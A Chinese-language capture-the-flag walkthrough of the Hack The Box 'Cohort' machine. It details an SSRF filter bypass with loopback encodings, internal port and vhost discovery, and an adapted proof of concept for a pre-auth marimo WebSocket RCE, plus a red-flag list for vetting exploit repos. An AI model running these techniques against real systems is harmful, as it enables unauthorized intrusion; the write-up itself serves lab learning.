# HTB Cohort 解題筆記

- 靶機 IP:`<TARGET_IP>`
- 網域:`cohort.htb`
- 難度:Easy / Linux

---

## 第一階段總覽

```
rustscan / nmap 掃描 → 22、80、443,憑證 SAN 有 *.cohort.htb → 設定 hosts
→ 網站的 Client Insights 頁面會替使用者抓取 URL → SSRF
→ 用 127.1 繞過 loopback 黑名單 → 用 SSRF 掃內部 port → 5000、8888
→ 8888 是 marimo → 讀 marimo 原始碼找到 /api/version → 版本 0.20.4
→ GitHub Advisory:CVE-2026-39987,/terminal/ws 免驗證 RCE
→ SSRF 只能發 GET,打不了 WebSocket → 用 SSRF 爆破 127.1 路徑
→ /status 洩漏 vhost nb-1be3782a8afd3ad5.cohort.htb → 直接連到 marimo
→ 改寫 advisory 的 PoC(wss + 略過自簽憑證)→ RCE(marimo)
→ reverse shell → 升級 TTY → user.txt
```

---

## 1. 資訊蒐集(Recon)

### 指令

```bash
rustscan -a <TARGET_IP> -- -sCV -Pn -oA rustscan
```

rustscan 先找出開放的 port,再把 `--` 之後的參數交給 nmap。輸出檔 `rustscan.nmap` 檔頭顯示實際執行的是 `nmap -vvv -p 22,80,443 -4 -sCV -Pn -oA rustscan`。

輸出(`rustscan.nmap`,省略主機金鑰與憑證本體):

```
PORT    STATE SERVICE  REASON         VERSION
22/tcp  open  ssh      syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
80/tcp  open  http     syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to https://cohort.htb/
443/tcp open  ssl/http syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
| ssl-cert: Subject: commonName=cohort.htb/organizationName=Cohort Analytics
| Subject Alternative Name: DNS:cohort.htb, DNS:*.cohort.htb
| Issuer: commonName=cohort.htb/organizationName=Cohort Analytics
| Not valid before: 2026-06-01T18:47:07
| Not valid after:  2126-05-08T18:47:07
|_http-title: Did not follow redirect to https://cohort.htb/
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### 結果

| Port | 服務 | 版本 |
|---|---|---|
| 22 | SSH | OpenSSH 9.6p1 Ubuntu |
| 80 | HTTP | nginx 1.24.0,導向 `https://cohort.htb/` |
| 443 | HTTPS | nginx 1.24.0 |

### 設定 hosts

```bash
sudo nvim /etc/hosts
```

加入:

```
<TARGET_IP>  cohort.htb
```

### 觀念:TLS 憑證的 CN 與 SAN

憑證用來證明「這台伺服器是某個網域」。瀏覽器會比對網址的主機名稱與憑證上列出的名稱,不符就警告。

| 欄位 | 說明 |
|---|---|
| Subject **CN**(Common Name) | 舊欄位,只能放一個名稱。現代瀏覽器已經不看 |
| **SAN**(Subject Alternative Name) | 擴充欄位,可列多個名稱(網域或 IP),一張憑證涵蓋多個網域。瀏覽器只認這個 |

```
Subject Alternative Name: DNS:cohort.htb, DNS:*.cohort.htb
```

- `cohort.htb`:主網域。
- `*.cohort.htb`:萬用字元,涵蓋**一層**子網域(`xxx.cohort.htb`)。`a.b.cohort.htb` 不算,`cohort.htb` 本身也不含,所以另外列出。

SAN 會直接洩漏伺服器服務的名稱。看到萬用字元,代表有子網域存在,只是名稱沒公開。

查看 SAN 的方法:

```bash
openssl s_client -connect <TARGET_IP>:443 </dev/null 2>/dev/null | openssl x509 -noout -text | grep -A1 'Subject Alternative Name'
```

nmap 的 `-sC` 會跑 `ssl-cert` 腳本印出同樣內容;瀏覽器點網址列的鎖頭也看得到。

---

## 2. 網站觀察:Client Insights 頁面

在網站上點連結,找到 `https://cohort.htb/portal.html`(Client Insights - Register a report source URL)。

| 欄位 | 內容 |
|---|---|
| Source URL | 要伺服器去抓的網址 |
| Expected format | CSV / JSON / NDJSON / Parquet(送出的值為小寫 `csv`、`json`…) |
| Validate source | 送出 |

頁面說明:伺服器會去抓一次這個網址,回報是否可達,並顯示一段預覽。另外註明 `For security, internal and loopback addresses are rejected.`

「伺服器替我去抓我指定的網址,並把內容給我看」,就是 **SSRF(Server-Side Request Forgery)** 的典型入口:請求是從伺服器發出的,所以能碰到伺服器自己才看得到的位置(127.0.0.1、內網)。

### 繞過 loopback 黑名單

在 Source URL 輸入:

```
https://127.1
```

結果:

```
Reachable. HTTP 200 (text/html)
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
...
<title>Cohort Analytics</title>
...
<script src="/assets/app.js" defer></script>
```

伺服器抓到了自己的首頁。

### 觀念:為什麼 `127.1` 能繞過

- 黑名單通常用字串比對擋 `127.0.0.1`、`localhost`。
- IPv4 位址允許省略中間的 0:`127.1` 會被解析成 `127.0.0.1`。字串不一樣,比對就漏掉,但連線時仍然連到本機。
- 同類寫法還有十進位 `2130706433`、八進位 `0177.0.0.1`、`[::ffff:127.0.0.1]`。

頁面背後的 API 是 `POST /api/validate`,body 為 JSON:`{"url": "...", "format": "csv"}`。之後都改用終端機直接打這個 API。

---

## 3. 用 SSRF 掃描內部 port

### 3.1 產生 port 清單

```bash
seq 1 10000 > ports.txt
```

### 3.2 ffuf

```bash
ffuf -u https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "https://127.1:FUZZ", "format": "csv"}' -w ports.txt -fs 86
```

輸出:

```
 :: Method           : POST
 :: URL              : https://cohort.htb/api/validate
 :: Wordlist         : FUZZ: /home/kali/CyberSec/htblabs/cohort/ports.txt
 :: Header           : Content-Type: application/json
 :: Data             : {"url": "https://127.1:FUZZ", "format": "csv"}
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 86
________________________________________________

22                      [Status: 200, Size: 118, Words: 14, Lines: 1, Duration: 91ms]
80                      [Status: 200, Size: 118, Words: 14, Lines: 1, Duration: 65ms]
443                     [Status: 200, Size: 1077, Words: 71, Lines: 1, Duration: 69ms]
5000                    [Status: 200, Size: 118, Words: 14, Lines: 1, Duration: 111ms]
8888                    [Status: 200, Size: 118, Words: 14, Lines: 1, Duration: 297ms]
:: Progress: [10000/10000] :: Job [1/1] :: 101 req/sec :: Duration: [0:00:54] :: Errors: 0 ::
```

5000、8888 是外部 nmap 看不到、只開在 loopback 上的服務。

### 參數

| 參數 | 意義 |
|---|---|
| `-u` | 目標 URL(必填) |
| `-X POST` | HTTP 方法 |
| `-H 'Content-Type: application/json'` | 告訴後端 body 是 JSON,否則後端可能不當 JSON 解析 |
| `-d '...'` | 請求 body。JSON 的 key 也要加雙引號 |
| `-w ports.txt` | 字典。每一行依序替換到 `FUZZ` 出現的位置 |
| `-fs 86` | 過濾掉回應大小為 86 的結果 |

### 觀念:ffuf 的 FUZZ 與過濾

- 給了 `-w` 卻沒放 `FUZZ`,ffuf 會報 `Keyword FUZZ defined, but not found in headers, method, URL or POST data.`,只送 1 個請求。
- 這個 API 不管內部 port 開不開,自己都回 HTTP 200,所以**不能用狀態碼過濾**。要先手動各打一個開著的 port 與沒開的 port,比較回應差在哪:
  - 長度固定 → `-fs 長度`
  - 有固定的錯誤字串 → `-fr '字串'`(錯誤訊息若含 port 號,長度會隨位數變動,`-fr` 較穩)
- ffuf 的 `Size` 是回應 body 的位元組數,與 `curl -s -o /dev/null -w '%{size_download}\n' ...` 得到的數字相同。

### 觀念:同一個旗標,在不同工具意義不同

| 工具 | `-u` |
|---|---|
| curl | `--user`,帳號密碼(`-u user:pass`)。網址直接寫成參數,不需要旗標 |
| ffuf | URL,必填 |

不確定時直接查:`curl --help all | grep -- ' -u'`、`ffuf -h 2>&1 | grep -- ' -u'`。

---

## 4. 看清楚內部服務

### 4.1 大小 118 是什麼

```bash
curl -k https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "https://127.1:5000", "format": "csv"}' -i
```

```
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Content-Type: application/json
Content-Length: 118
Connection: keep-alive

{"ok": false, "message": "Could not reach the source: [SSL: WRONG_VERSION_NUMBER] wrong version number (_ssl.c:1000)"}
```

#### 觀念:`WRONG_VERSION_NUMBER`

- 我用 `https://`,所以伺服器端先送出 TLS 握手(ClientHello),期待對方回 TLS 的 ServerHello。
- 5000 只講純 HTTP,回的是一般文字。TLS 函式庫把開頭的位元組當成 TLS 的版本欄位解析,對不上,就報 `WRONG_VERSION_NUMBER`。
- 所以大小 118 只代表「port 有開,但不講 TLS」。改用 `http://` 才看得到真正內容。

#### 觀念:curl 網址要寫 scheme

網址只寫 `cohort.htb/api/validate` 時,curl 預設用 `http://`,打到 80 port,nginx 回 `301 Moved Permanently`、`Location: https://cohort.htb/api/validate`。curl 預設不跟隨導向,所以只拿到 301。網址前面要寫 `https://`。

### 4.2 改用 http

```bash
curl -k https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "http://127.1:5000", "format": "csv"}' -i
```

```
{"ok": true, "fetched_status": 405, "content_type": "application/json", "preview": "{\"ok\": false, \"message\": \"Method not allowed.\"}", "message": "Source responded with an error status."}
```

5000 不收 GET。SSRF 只會發 GET,這個服務先擱著。

```bash
curl -k https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "http://127.1:8888", "format": "csv"}' -i
```

```
{"ok": true, "fetched_status": 200, "content_type": "text/html; charset=utf-8", "preview": "\n<!DOCTYPE html>\n<html lang=\"en\">\n<head>\n<meta charset=\"UTF-8\">\n<meta name=\"viewport\" content=\"width=device-width, initial-scale=1.0\">\n<title>marimo</title>\n</head>\n ... <form method=\"POST\" action=\"/auth/login\" ... Access Token / Password</label>\n ... Login</button>\n ...", "message": "Source reachable."}
```

8888 是 **marimo**(Python notebook 伺服器)的登入頁,表單送往 `POST /auth/login`,欄位是 `Access Token / Password`。

### 4.3 用 jq 取出 preview

```bash
curl -sk https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "http://127.1:8888", "format": "csv"}' | jq -r '.preview' > res_8888.html
```

```bash
cat res_8888.html
```

```html
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>marimo</title>
</head>
...
  <form method="POST" action="/auth/login" ...>
      <label for="password" ...>Access Token / Password</label>
      <input id="password" name="password" type="password" ...>
    <button type="submit" ...>Login</button>
...
```

#### 觀念:jq

語法:`jq [選項] '篩選器' [檔案]`

| 寫法 | 作用 |
|---|---|
| `jq . 檔案` | `.` 代表整份輸入原樣輸出,jq 會自動排版 |
| `jq '.preview'` | 取出最外層物件的 `preview` 欄位;巢狀用 `.data.code` |
| `-r` | raw output:把 JSON 字串的跳脫字元解碼(`\n` → 換行、`\"` → `"`),去掉前後引號,輸出真正的文字 |
| `jq -r '.message'` | 只看 message 欄位的純文字 |
| `jq '.ok, .fetched_status'` | 一次取多個欄位 |
| `jq 'keys'` | 列出物件有哪些欄位 |

- 為什麼有跳脫:JSON 字串裡不能直接放換行與雙引號,API 把 HTML 塞進 `preview` 時轉成 `\n`、`\"`。`-r` 把它還原。
- 取不存在的欄位(例如拼錯成 `.perview`)會得到 `null`,不會報錯。看到 `null` 先檢查欄位名稱。

#### 觀念:重導向與管線常見錯誤

| 寫法 | 結果 | 原因 |
|---|---|---|
| `jq -r '.preview' f.json > f.json` | 檔案變空 | shell 先處理 `>`,把 `f.json` 清空,jq 才開始讀。輸入與輸出不能是同一個檔 |
| `curl ... \| jq -r '.preview' f.json` | `curl: Failed writing body` | jq 有給檔名就不讀 stdin;jq 結束後管線讀端關閉,curl 寫不出去 |
| `curl -i ... \| jq` | `jq: parse error: Invalid numeric literal at line 1, column 9` | `-i` 把 HTTP 標頭也印出,jq 從 `HTTP/1.1 200 OK` 開始解析 |
| `curl ... \| jq`(沒加 `-s`) | 出現 `% Total % Received ...` | 輸出接管線時 curl 會顯示進度表,`-s` 關掉 |

---

## 5. 確認 marimo 版本

登入頁沒有版本號。marimo 是開源軟體,所以去讀它的原始碼,找「哪個路由會回報版本」。

### 5.1 翻原始碼

在 GitHub 的 `marimo-team/marimo` repo:

```
repo 首頁 → marimo/ → _server/ → api/ → endpoints/ → health.py
```

- `api/` 底下:`auth.py`(驗證邏輯)、`router.py`(各組路由掛在哪個前綴)、`endpoints/`(每個功能一組路由)。
- `health.py` 第 24 行:`from marimo._version import __version__`。
- 右側 Symbols 面板點 `version`,跳到第 131–144 行:

```python
@router.get("/api/version")
@requires("read")
async def version(request: Request) -> PlainTextResponse:
    ...
    return PlainTextResponse(__version__)
```

- References 顯示第 89–91 行的 `"version": __version__` 屬於 `@router.get("/api/status")`、`@requires("edit")`。

終端機版本:

```bash
curl -s https://raw.githubusercontent.com/marimo-team/marimo/main/marimo/_server/api/endpoints/health.py | grep -nE '@router\.(get|post)|requires\(|__version__'
```

### 5.2 用 SSRF 問版本

```bash
curl -sk https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "http://127.1:8888/api/version", "format": "csv"}'
```

```
{"ok": true, "fetched_status": 200, "content_type": "text/plain; charset=utf-8", "preview": "0.20.4", "message": "Source reachable."}
```

```bash
curl -sk https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "http://127.1:8888/api/status", "format": "csv"}'
```

```
{"ok": true, "fetched_status": 401, "content_type": "application/json", "preview": "{\"detail\":\"Authorization header required\"}", "message": "Source responded with an error status."}
```

版本是 **0.20.4**。

### 觀念:讀開源原始碼找「會洩漏版本的路由」

- 讀原始碼不是為了知道目標的版本,而是找「問哪個路徑,目標會自己回報版本」。路由名稱跨版本通常不變,所以用最新版找到的路徑,舊版多半也有;打目標,回來的才是它實際的版本。打下去 404,就在 GitHub 分支選單切到 **Tags** 看舊版,或用 **History / Blame** 看路由何時加入。
- 版本常洩漏的位置:免登入的 health / status / version API、前端靜態檔或 JS bundle、回應標頭、錯誤頁。
- 用資料夾名稱依功能猜位置:server → api → endpoints / routes。
- 檔頭的 import 是線索:引入版本變數(`__version__`)的檔案,就有路由會回報版本。
- 讀路由裝飾器:
  - `@router.get("路徑")`:方法與路徑
  - `@requires("read")` / `@requires("edit")`:權限等級
  - `return ...`:回應內容
- SSRF 只能發 GET、不能帶標頭 → 只挑 GET 且權限要求低的路由。
- GitHub 介面:**Symbols** 面板列出檔案內所有函式,點名稱直接跳到定義;**References** 列出同名符號出現的位置;網址加 `#L131-L144` 標示行數;**Raw** / `raw.githubusercontent.com` 取得原始檔,配合 grep 一次列出所有路由。

---

## 6. 找漏洞:GitHub Advisory Database

`https://github.com/advisories` 搜尋 `marimo`,結果中的
`Marimo: Pre-Auth Remote Code Execution via Terminal WebSocket Authentication Bypass`(Critical,CVE-2026-39987,GHSA-2679-6mx9-h9xc):

| 欄位 | 值 |
|---|---|
| Package | marimo (pip) |
| Affected versions | `< 0.23.0` |
| Patched versions | `0.23.0` |
| CVSS v4 | 9.3,`AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H` |
| CWE | CWE-306(關鍵功能缺少驗證) |

成因:WebSocket 端點 `/terminal/ws` 只檢查執行模式與平台支援,沒有呼叫驗證就 `websocket.accept()`,接著 `pty.fork()` 開出一個 shell。其他 WebSocket 端點(如 `/ws`)有呼叫 `validate_auth()`。

目標 0.20.4 < 0.23.0,受影響。

### 觀念:GitHub Advisory Database 怎麼用

- 開源套件的漏洞資料庫,收錄 CVE 與 GitHub 自己發布的 GHSA,依生態系分類(pip、npm、Maven、Go…)。
- 首頁:搜尋框(CVE / GHSA ID、套件名、嚴重度)、左側生態系篩選、右上 Severity / CWE / Sort。
- 搜尋結果每一筆:標題(漏洞類型)、嚴重度標籤(Critical > High > Moderate > Low)、`Unreviewed`(GitHub 未審核)、CVE 編號 + 套件(生態系)+ 日期。
- 挑漏洞:**Critical + RCE + Pre-Auth(免登入)** 優先。
- 單篇頁面:

| 區塊 | 看什麼 |
|---|---|
| Package / Affected / Patched versions | 跟目標版本比對 |
| Summary | 一句話講漏洞 |
| Root Cause | 哪個檔案哪幾行出問題 |
| Attack Chain | 攻擊步驟 |
| Proof of Concept | 證明漏洞存在的最小利用程式 |
| CVSS | `AV:N` 網路可達、`PR:N` 不需權限、`UI:N` 不需受害者互動 |
| EPSS | 被實際利用的機率 |
| CWE | 弱點類型 |
| References | 修補 PR / commit(diff 最精確)、NVD、CISA KEV(已遭實際利用)、研究文章 |

### 觀念:Advisory 與 exploit repo 的差別

| | Advisory | Exploit repo |
|---|---|---|
| 寫給誰 | 防守方:維護者、使用者 | 研究者、滲透測試人員 |
| 目的 | 通知哪些版本有洞、升級到哪一版 | 可直接執行的攻擊工具 |
| PoC | 不一定有;有的話是證明漏洞存在的最小範例 | 主體 |

GitHub 的 Dependabot 拿這個資料庫比對專案依賴並提醒升級。攻擊者用 advisory:確認版本受影響 → 讀 Root Cause 理解觸發點 → 改寫最小 PoC → 看修補 diff → 拿 CVE 編號找現成工具。

### 觀念:執行別人的 exploit 前怎麼審查

- 看 repo 外觀:建立時間、commit 歷史、star / fork。全部檔案幾分鐘內建完、README 提到不存在的檔案 → 多半是模板或 AI 生成,可信度低。
- 只讀不跑:

```bash
curl -s 'https://api.github.com/repos/<owner>/<repo>/git/trees/main?recursive=1' | jq -r '.tree[] | "\(.type) \(.size // "-") \(.path)"'
curl -s https://raw.githubusercontent.com/<owner>/<repo>/main/<檔案>
```

- 危險訊號:
  - 混淆:長串 base64 / hex、`exec()`、`eval()`、`compile()`、`marshal`、`zlib.decompress`、`__import__`
  - 連到目標以外的主機:硬編碼 IP / 網域、pastebin、Discord webhook、Telegram
  - 在本機執行指令:`os.system`、`subprocess`、`curl | bash`
  - 讀本機敏感檔:`~/.ssh`、`~/.aws`、瀏覽器 cookie
  - `requirements.txt` 的套件名稱拼字(typosquatting)、`setup.py` 安裝鉤子
  - 二進位檔、`.pyc`、壓縮檔
- 還要確認能不能用:跟 advisory 的 PoC 比對協定與資料格式。例如送 `{"type": "exec", "command": "id"}` 這種 JSON 給 PTY,bash 只會把整串 JSON 當成一行指令。
- 真的要跑:在 VM / 容器、venv 裡安裝依賴。

---

## 7. 找一條直接連到 8888 的路

### 觀念:WebSocket 是什麼,為什麼 SSRF 打不了

HTTP 是一問一答:client 發請求、server 回應,結束。server 不能主動送資料。

網頁終端機需要:每按一個鍵就送出;程式輸出隨時持續推回畫面。一問一答做不到。

WebSocket 的做法:

```
client ──GET + Upgrade: websocket──────▶ server
         Connection: Upgrade
         Sec-WebSocket-Key: ...
         Sec-WebSocket-Version: 13
client ◀──101 Switching Protocols─────── server
之後:同一條 TCP 連線一直開著,雙方隨時都能送訊息(frame)
```

HTTP 像寄信,寄一封回一封;WebSocket 像打電話,接通之後雙方隨時講。

marimo 的終端機:

```
瀏覽器終端機畫面 ◀──WebSocket──▶ /terminal/ws ◀──▶ 伺服器上的 bash(PTY)
```

marimo 開發者因為需要持久的雙向連線,把終端機設計成 WebSocket(`@router.websocket("/ws")`)。攻擊者沒得選:端點講 WebSocket,就只能用 WebSocket,用普通 GET 去打,伺服器看不到 `Upgrade` 就拒絕。

這個 SSRF 只發一次普通 GET、不能加標頭、拿到回應就斷線、不能送後續 frame → 握手做不完。**需要一條能直接連到 8888 的路。**

### 觀念:怎麼知道一個網址是 WebSocket 端點

每個 WebSocket 連線的第一步都是一個 HTTP 請求,之後才升級。所以它有網址、走同一個 443、經過同一個 nginx,從外面看跟一般頁面沒有差別。判斷的線索:

**1. 路徑名稱**

`/ws`、`/terminal/ws`、`/socket`、`/socket.io`、`/cable`、`/hub` 慣例上是 WebSocket。只是提示,不是證據。

**2. advisory 的描述**

advisory 的標題、內容寫「WebSocket endpoint」,PoC `import websocket`、URL 用 `ws://` / `wss://`。

**3. 原始碼裡的路由類型**

在 repo 搜尋端點路徑,看它怎麼註冊:

| 寫法 | 代表 |
|---|---|
| `@router.get(...)`、`@router.post(...)` | HTTP |
| `@router.websocket(...)`、`WebSocketRoute(...)`、handler 參數型別是 `WebSocket` | WebSocket |

handler 裡出現 `websocket.accept()`、`receive_text()`、`send_text()` 就能確定。

**4. 前端 JavaScript**

瀏覽器要用這個功能,前端一定有 `new WebSocket("wss://...")`:

- DevTools → Network → 篩選 `WS`:操作該功能時會出現請求,Status `101`,點進去的 Messages 分頁列出每個 frame。
- DevTools → Sources,`Ctrl+Shift+F` 全域搜尋 `WebSocket` 或端點路徑。登入頁載入的 JS bundle 常常就有這些字串。

**5. 回應不對勁**

用瀏覽器網址列、curl、SSRF 這類普通 GET 去要 WebSocket 端點,拿不到頁面,回來的是錯誤或奇怪的回應,而不是 HTML 或 JSON。打一個端點得到的既不是頁面也不是 JSON,就該想到它可能需要另一種協定。

**看不到的功能就本地重現**

功能在登入後面、自己看不到時,在自己的機器裝同一個版本(例如 `pip install marimo==0.20.4`、`marimo edit`),打開那個功能,用 DevTools 觀察它的請求。研究漏洞時常用這個做法。

### 觀念:虛擬主機(vhost)與 Host 標頭

- 同一個 IP:port 上,nginx 依 HTTP 的 `Host` 標頭(HTTPS 另有 SNI)決定交給哪個站台或後端(`proxy_pass`)。
- 憑證 SAN 的 `*.cohort.htb` 暗示有子網域;其中可能有一個被 nginx 反向代理到內部服務。

### 觀念:subdomain 與 vhost

| | subdomain | vhost |
|---|---|---|
| 層次 | DNS:一個名字 | Web 伺服器:一份設定 |
| 誰決定去哪 | DNS 把名字解析成 IP | nginx 依 `Host` 標頭分派 |

一個子網域常常就是同一 IP 上的一個 vhost。要用哪種爆破,看名字能不能被 DNS 解析:

| 情況 | 做法 |
|---|---|
| 有公開 DNS | DNS 爆破(`gobuster dns` 等) |
| HTB / 內網,名字只在 `/etc/hosts` | vhost 爆破:連同一個 IP,只換 `Host` 標頭 |

驗證:`getent hosts test.cohort.htb` 解析不到 → 用 vhost 爆破。

`ffuf -u https://FUZZ.cohort.htb/` 這種寫法會讓 ffuf 對每個名字做 DNS 解析,HTB 的子網域全都解析不到。正確寫法是目標固定、只改標頭。

### 7.1 vhost 爆破

```bash
ffuf -u https://cohort.htb/ -H 'Host: FUZZ.cohort.htb' -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -fc 301
```

```
 :: Method           : GET
 :: URL              : https://cohort.htb/
 :: Wordlist         : FUZZ: /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.cohort.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response status: 301
________________________________________________

:: Progress: [110000/110000] :: Job [1/1] :: 684 req/sec :: Duration: [0:02:43] :: Errors: 0 ::
```

| 參數 | 作用 |
|---|---|
| `-H 'Host: FUZZ.cohort.htb'` | 每個請求換一個 Host |
| `-fc 301` | 過濾狀態碼 301。nginx 對不認得的 Host 一律回 301(預設 server block),存在的 vhost 會回別的。多個用逗號:`-fc 301,404` |
| `-mc 200` | 反過來,只保留指定狀態碼 |

11 萬筆沒有任何結果,代表名稱不在字典裡(很可能是隨機字串)。字典爆不出來,就改找「伺服器自己洩漏名稱」的地方。

### 7.2 用 SSRF 爆破 localhost 的路徑

有些狀態頁、管理頁只開放給 `127.0.0.1`,外部打不到,而 SSRF 的請求正好來自 localhost。

```bash
ffuf -u https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "https://127.1/FUZZ", "format": "csv"}' -w /usr/share/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-lowercase-2.3-medium.txt -fs 1077
```

```
assets                  [Status: 200, Size: 308, Words: 18, Lines: 1, Duration: 138ms]
status                  [Status: 200, Size: 548, Words: 17, Lines: 1, Duration: 1460ms]
api                     [Status: 200, Size: 192, Words: 20, Lines: 1, Duration: 1626ms]
```

`-fs 1077` 濾掉的是首頁的大小。

#### 觀念:SPA fallback 與結尾斜線

- 這個網站是單頁應用(SPA)。nginx 常設定 `try_files $uri $uri/ /index.html`:找不到的路徑一律回首頁,交給前端 JS 處理。所以不存在的路徑也是 200、同樣大小。路徑爆破前要先量「回首頁」的大小,再 `-fs` 過濾。
- nginx 的 `location` 比對中,`/status` 與 `/status/` 是兩個不同路徑。精確比對 `location = /status` 只吃沒有斜線的版本;加了斜線就掉進 fallback,拿到首頁。驗證 ffuf 的結果時,要照命中的原樣打。

### 7.3 /status

```bash
curl -sk https://cohort.htb/api/validate -X POST -H 'Content-Type: application/json' -d '{"url": "https://127.1/status", "format": "csv"}' | jq -r '.preview'
```

```json
{"service":"cohort-edge","status":"ok","generated_by":"nginx","upstreams":[{"name":"marketing","host":"cohort.htb","root":"/var/www/cohort"},{"name":"insights-api","host":"cohort.htb","path":"/api/","target":"127.0.0.1:5000"},{"name":"notebooks","host":"nb-1be3782a8afd3ad5.cohort.htb","target":"127.0.0.1:8888","note":"internal analyst workspace, not for external use"}]}
```

| upstream | Host | 後端 |
|---|---|---|
| marketing | `cohort.htb` | `/var/www/cohort` 靜態網站 |
| insights-api | `cohort.htb` 的 `/api/` | `127.0.0.1:5000` |
| notebooks | `nb-1be3782a8afd3ad5.cohort.htb` | `127.0.0.1:8888`(marimo) |

nginx 會把 `Host: nb-1be3782a8afd3ad5.cohort.htb` 的請求轉給 `127.0.0.1:8888`,包含 WebSocket 升級。這就是直接連到 marimo 的路。

```bash
sudo nvim /etc/hosts
```

```
<TARGET_IP>  cohort.htb nb-1be3782a8afd3ad5.cohort.htb
```

瀏覽器開 `https://nb-1be3782a8afd3ad5.cohort.htb/`,被導向 `https://nb-1be3782a8afd3ad5.cohort.htb/auth/login?next=https%3A%2F%2Fnb-1be3782a8afd3ad5.cohort.htb%2F`,是 marimo 的登入頁。`next` 參數記住登入後要回去的網址;`%3A%2F%2F` 是 URL 編碼的 `://`(`%3A` = `:`,`%2F` = `/`)。`/terminal/ws` 不檢查登入,所以登入頁可以不理。

---

## 8. 改寫 advisory 的 PoC

### 8.1 原始 PoC 逐行

```python
import websocket                 # websocket-client 套件
import time

ws = websocket.WebSocket()       # 建立 WebSocket 物件
ws.connect('ws://TARGET:2718/terminal/ws')   # 握手:GET + Upgrade → 101
time.sleep(2)                    # 等對面的 shell 起來

try:                             # 清掉初始輸出(提示字元、banner)
    while True:
        ws.settimeout(1)
        ws.recv()                # 讀到 1 秒沒資料 → timeout 跳出
except:
    pass

ws.settimeout(10)
ws.send('id\n')                  # 像在終端機打 id 再按 Enter
time.sleep(2)
print(ws.recv())                 # 讀輸出
ws.close()
```

- `import websocket` 是 **websocket-client**(Kali 套件 `python3-websocket`)。另一個 `websockets`(多一個 s)是 asyncio 版本,API 不同。
- `\n` 的原因:PTY 把收到的文字當成鍵盤輸入,`\n` 就是 Enter。
- PoC 用 `ws://TARGET:2718`:作者的測試環境直接連 marimo 預設 port 2718,沒有 TLS。

### 8.2 要改的地方

#### URL

```
https://nb-1be3782a8afd3ad5.cohort.htb/auth/login?next=...
└─┬─┘   └──────────────┬─────────────┘└────┬────┘└───┬───┘
scheme              host                 path      query
```

| 部分 | 改成 | 原因 |
|---|---|---|
| scheme | `wss` | WebSocket over TLS |
| host | `nb-1be3782a8afd3ad5.cohort.htb` | 轉到 marimo 的 vhost |
| port | 省略 | `wss` 預設 443 |
| path | `/terminal/ws` | 漏洞端點 |
| query | 拿掉 | 只是登入導向用的 |

```
wss://nb-1be3782a8afd3ad5.cohort.htb/terminal/ws
```

#### 觀念:ws 與 wss

| scheme | 協定 | 加密 | 預設 port |
|---|---|---|---|
| `http` | HTTP | 無 | 80 |
| `https` | HTTP over TLS | 有 | 443 |
| `ws` | WebSocket | 無 | 80 |
| `wss` | WebSocket over TLS | 有 | 443 |

WebSocket 一開始就是一個 HTTP 請求(握手),所以 `ws`/`wss` 對應 `http`/`https`,底下走同一套 TCP / TLS。

websocket-client 對三種寫法的解析(`websocket._url.parse_url`):

```
ws://h/p     → ('h', 80,  '/p', False)
wss://h/p    → ('h', 443, '/p', True)
https://h/p  → ERR scheme https is invalid
```

| 寫法 | 結果 |
|---|---|
| `ws://` | 連 80,nginx 回 301(不是 101),握手失敗 |
| `https://` | websocket-client 不接受這個 scheme |
| `wss://` | 連 443,先 TLS 再握手,正確 |

連線那端的 port 講什麼協定,scheme 就要對上。

#### 自簽憑證

```bash
echo | openssl s_client -connect <TARGET_IP>:443 -servername cohort.htb
```

```
subject=O=Cohort Analytics, CN=cohort.htb
issuer=O=Cohort Analytics, CN=cohort.htb
Verify return code: 18 (self-signed certificate)
```

Python 預設設定連線:

```
SSLCertVerificationError: [SSL: CERTIFICATE_VERIFY_FAILED] certificate verify failed: self-signed certificate (_ssl.c:1130)
default verify_mode = 2
```

#### 觀念:TLS 憑證驗證

client 收到 server 的憑證後檢查:

1. 簽發者(issuer)是否為系統信任的 CA,或能串回信任的 CA(信任鏈)。Kali 的信任清單在 `/etc/ssl/certs`。
2. 憑證 SAN 是否包含連線的主機名稱。
3. 是否在有效期內。

全部通過才繼續,用來防止中間人冒充伺服器。自簽憑證的 `subject` 與 `issuer` 相同,自己簽給自己,不在任何信任清單裡,第 1 步就失敗。Python 預設 `verify_mode = 2`(`CERT_REQUIRED`)。

| 工具 | 略過憑證驗證 |
|---|---|
| curl | `-k` |
| ffuf | 預設不驗證 |
| 瀏覽器 | 進階 → 仍要前往 |
| Python requests | `verify=False` |
| websocket-client | `WebSocket(sslopt={"cert_reqs": ssl.CERT_NONE})` |

| 片段 | 意思 |
|---|---|
| `import ssl` | 載入 Python 內建 TLS 模組。沒有它,`ssl.CERT_NONE` 會 `NameError: name 'ssl' is not defined` |
| `sslopt=` | 交給底層 TLS 的設定 |
